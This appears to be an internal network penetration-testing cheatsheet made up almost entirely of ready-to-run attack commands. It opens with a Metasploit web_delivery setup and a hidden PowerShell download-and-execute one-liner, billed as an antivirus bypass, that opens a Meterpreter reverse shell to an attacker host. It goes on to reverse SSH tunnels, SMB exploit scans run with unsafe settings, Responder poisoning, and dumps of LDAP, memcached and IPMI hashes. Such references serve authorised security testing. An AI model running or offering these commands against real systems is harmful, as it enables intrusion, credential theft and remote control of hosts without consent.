# Internal Network Pentest Cheatsheet

## Powershell Meterpreter Reverse shell (Antivirus Bypass)
```
use exploit/multi/script/web_delivery
set SRVHOST 192.168.0.1
set SRVPORT 8443
set SSL true
set target 2
set URIPATH ps
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 192.168.0.1
set LPORT 443
run -j

powershell.exe -nop -w hidden -c [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true};$g=new-object net.webclient;$g.proxy=[Net.WebRequest]::GetSystemWebProxy();$g.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;IEX $g.downloadstring('https://192.168.0.1:8443/ps');
```

## Traffic
```sh
# Monitor
tcpdump -vv -i eth0 port not 22

# Find PID from listening network port
ss -pet | egrep $PORT
```


## Tunnels
```sh
## Reverse SSH Tunnel
nohup ssh user@vps -p 22 -f -N -R 2222:127.0.0.1:22

# Expose Remote Service
ssh user@vps -p 22 -f -N -R 2223:127.0.0.1:8834
socat TCP-LISTEN:2224,su=nobody,fork,reuseaddr TCP-CONNECT:127.0.0.1:2223
```

## Services
```
db_nmap -T4 -p- -sV -sC -O -v -n --open --max-hostgroup 4 -oA nmap.tcp -iL hosts.txt
db_nmap -T4 -p1-1000 -sU -sV -sC -v -n --open --max-hostgroup 4 -oA nmap.udp -iL hosts.txt
```

## SSL/TLS versions
```
sslscan --no-ciphersuites --no-fallback --no-renegotiation --no-compression --no-heartbleed --no-cipher-details --no-groups --no-sigs --bugs --verbose --xml=sslscan.xml --targets=sslscan.targets.txt
```

## Sniper
```
git clone https://github.com/1N3/Sn1per
Sn1per/install.sh
sniper -w workspace -f /root/hosts.txt -m airstrike
sniper -w workspace -f /root/hosts.txt -m nuke
```
## EyeWitness
```
git clone https://github.com/ChrisTruncer/EyeWitness
EyeWitness/EyeWitness.py --active-scan --prepend-https --web -f http_hosts.txt 
```

## Responder
```
git clone https://github.com/SpiderLabs/Responder
Responder/Responder.py -I eth0 -wrf
```

## SMB
```
nmap --script=smb-vuln-conficker.nse,smb-vuln-cve2009-3103.nse,smb-vuln-cve-2017-7494.nse,smb-vuln-ms06-025.nse,smb-vuln-ms07-029.nse,smb-vuln-ms08-067.nse,smb-vuln-ms10-054.nse,smb-vuln-ms10-061.nse,smb-vuln-ms17-010.nse,smb-vuln-regsvc-dos.nse --script-args=unsafe=1 -p445 -Pn -n -T4 -v --max-hostgroup=2 -oA smb-vulns -iL hosts.txt
```
Pass the Hash: https://www.offensive-security.com/metasploit-unleashed/psexec-pass-hash/

## LDAP
```
pip install ldap3 dnspython ldapdomaindump
ldapdomaindump -u "DOMAIN\user" -o /root/ldap 192.168.0.1
```

## Memcached (11211/tcp)
```
apt install libmemcached-tools
memccat --servers 192.168.0.1 `memcdump --servers 192.168.0.1`
```

## IPMI
https://www.thomas-krenn.com/en/wiki/Security_Recommendations_for_Remote_Maintenance_Features_for_IPMI_Chips_with_ATEN-Software
- http://ip-of-ipmi/save_config.bin
- http://ip-of-ipmi/save_config
- http://ip-of-ipmi/images/Snapshot.bmp

Get users and their password hashes with `scanner/ipmi/ipmi_dumphashes`



